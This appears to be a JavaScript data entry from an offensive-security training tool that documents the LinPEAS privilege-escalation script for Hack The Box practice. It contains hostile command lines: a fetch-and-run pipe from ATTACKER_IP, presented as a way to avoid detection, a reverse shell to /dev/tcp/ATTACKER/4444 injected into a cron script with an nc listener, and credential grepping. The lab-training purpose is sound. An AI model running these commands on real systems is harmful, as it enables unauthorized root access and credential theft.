// NullPath Tool — LinPEAS (Tier 1 Depth Upgrade)
import { ToolCategory, ToolTier, Difficulty, HTBFrequency, AttackPhase } from '../schema.js';
export default {
  id: 'linpeas', name: 'LinPEAS', category: ToolCategory.POST_EXPLOIT, tier: ToolTier.TIER_1,
  platforms: ['Linux'], website: 'https://github.com/carlospolop/PEASS-ng', github: 'https://github.com/carlospolop/PEASS-ng',
  attackPhases: [AttackPhase.POST_EXPLOIT],
  whatItIs: {
    oneLiner: 'Automated Linux privilege escalation enumeration — finds misconfigs in seconds.',
    longDescription: 'LinPEAS (Linux Privilege Escalation Awesome Script) is a comprehensive enumeration script that searches for every possible privilege escalation vector on a Linux system. It checks SUID binaries, capabilities, cron jobs, writable paths, kernel exploits, credentials, and 100+ other vectors. Color-coded output highlights critical findings in red/yellow.',
    keyCapabilities: [
      'SUID/SGID binary enumeration', 'Capabilities analysis', 'Cron job inspection', 'Writable file/directory discovery',
      'Credential harvesting (config files, history, env vars)', 'Kernel exploit suggestion', 'Docker/container escape checks',
      'Network configuration analysis', 'User/group enumeration', 'Service configuration review',
    ],
  },
  installation: { methods: [{ platform: 'Download', command: 'curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh -o linpeas.sh', notes: 'Transfer to target' }], verifyCommand: 'chmod +x linpeas.sh && ./linpeas.sh -h', requiredPrivileges: 'None (runs as current user, finds escalation paths)' },
  coreConcepts: [
    { name: 'Color Coding', items: [
      { flag: 'RED/YELLOW', name: '95% PE vector', description: 'Almost certainly exploitable. Check immediately.', difficulty: Difficulty.BEGINNER },
      { flag: 'RED', name: 'High confidence', description: 'Strong privilege escalation indicator', difficulty: Difficulty.BEGINNER },
      { flag: 'CYAN', name: 'Users with console', description: 'Interactive users — potential targets', difficulty: Difficulty.BEGINNER },
      { flag: 'GREEN', name: 'Common info', description: 'Useful but not directly exploitable', difficulty: Difficulty.BEGINNER },
    ]},
    { name: 'Flags', items: [
      { flag: '-a', name: 'All checks', description: 'Run all checks (default behavior)', difficulty: Difficulty.BEGINNER },
      { flag: '-s', name: 'Super Fast', description: 'Skip some slower checks', difficulty: Difficulty.BEGINNER },
      { flag: '-P', name: 'Password', description: 'Supply known password for sudo checks', difficulty: Difficulty.INTERMEDIATE },
      { flag: '-D', name: 'Debug', description: 'Enable debug mode', difficulty: Difficulty.ADVANCED },
    ]},
  ],
  beginnerUsage: [
    { title: 'Transfer and Run', command: '# Attacker: Start web server\npython3 -m http.server 8080\n\n# Target: Download and run\ncurl http://ATTACKER_IP:8080/linpeas.sh | sh', explanation: 'Transfer LinPEAS to target and run directly. Pipe to sh so it doesn\'t touch disk.', output: '╔══════════╣ SUID binaries\n-rwsr-xr-x 1 root root /usr/bin/pkexec\n-rwsr-xr-x 1 root root /usr/local/bin/custom_app', nextStep: 'Check RED/YELLOW findings first. Look for SUID, writable cron jobs, exposed credentials.' },
    { title: 'Save Output for Later', command: './linpeas.sh | tee linpeas_output.txt', explanation: 'Run and save to file simultaneously. Review later without re-running.', tips: ['Pipe through less -R to preserve colors: cat linpeas_output.txt | less -R'] },
    { title: 'Run with Known Password', command: './linpeas.sh -P "user_password"', explanation: 'If you have the current user\'s password, LinPEAS checks sudo privileges.' },
  ],
  intermediateUsage: [
    { title: 'Focus on Credentials', command: './linpeas.sh | grep -A 5 "password\\|passwd\\|credential\\|secret"', explanation: 'Filter LinPEAS output for credential-related findings.' },
    { title: 'Check Specific Vectors', command: 'find / -perm -4000 -type f 2>/dev/null', explanation: 'Manual SUID check if LinPEAS is blocked. Finds all SUID binaries.' },
    { title: 'Writable Service Files', command: 'find / -writable -name "*.service" 2>/dev/null\nfind / -writable -name "*.timer" 2>/dev/null', explanation: 'Manually check for writable systemd service files — instant root if found.' },
  ],
  htbRecipes: [
    { name: 'LinPEAS → SUID Exploit', frequency: HTBFrequency.COMMON, difficulty: Difficulty.BEGINNER, commands: [
      { step: 1, command: 'curl http://ATTACKER_IP:8080/linpeas.sh | sh', description: 'Run LinPEAS on target' },
      { step: 2, command: 'Look for RED/YELLOW SUID binaries', description: 'Check GTFOBins for exploitation' },
      { step: 3, command: 'Visit https://gtfobins.github.io/#+suid for exploit commands', description: 'Copy the SUID exploit command' },
    ], seenIn: ['Many HTB Easy boxes'] },
    { name: 'Cron Job Hijack', frequency: HTBFrequency.COMMON, difficulty: Difficulty.BEGINNER, commands: [
      { step: 1, command: 'cat /etc/crontab', description: 'Check for writable scripts in cron' },
      { step: 2, command: 'echo "bash -i >& /dev/tcp/ATTACKER/4444 0>&1" >> /path/to/cron_script.sh', description: 'Inject reverse shell into writable cron script' },
      { step: 3, command: 'nc -lvnp 4444', description: 'Catch root shell when cron executes' },
    ], seenIn: ['HTB Easy/Medium Linux boxes'] },
  ],
  commonMistakes: [
    { mistake: 'Not reading the full output', why: 'LinPEAS generates thousands of lines. Easy to miss critical findings.', fix: 'Save to file: ./linpeas.sh | tee out.txt. Search for RED/YELLOW lines: grep "95%" out.txt' },
    { mistake: 'Running only LinPEAS and not manual checks', why: 'LinPEAS can miss custom configurations and application-specific vectors.', fix: 'Always supplement with manual checks: sudo -l, crontab, writable files, process enumeration.' },
    { mistake: 'Transferring to disk when detection matters', why: 'Touching disk creates artifacts.', fix: 'Pipe directly: curl http://x/linpeas.sh | sh — runs in memory.' },
  ],
  seeAlso: { tools: ['winpeas', 'linux-smart-enum', 'pspy'], technologies: [], externalLinks: [{ name: 'GTFOBins', url: 'https://gtfobins.github.io' }, { name: 'PEASS-ng', url: 'https://github.com/carlospolop/PEASS-ng' }] },
};
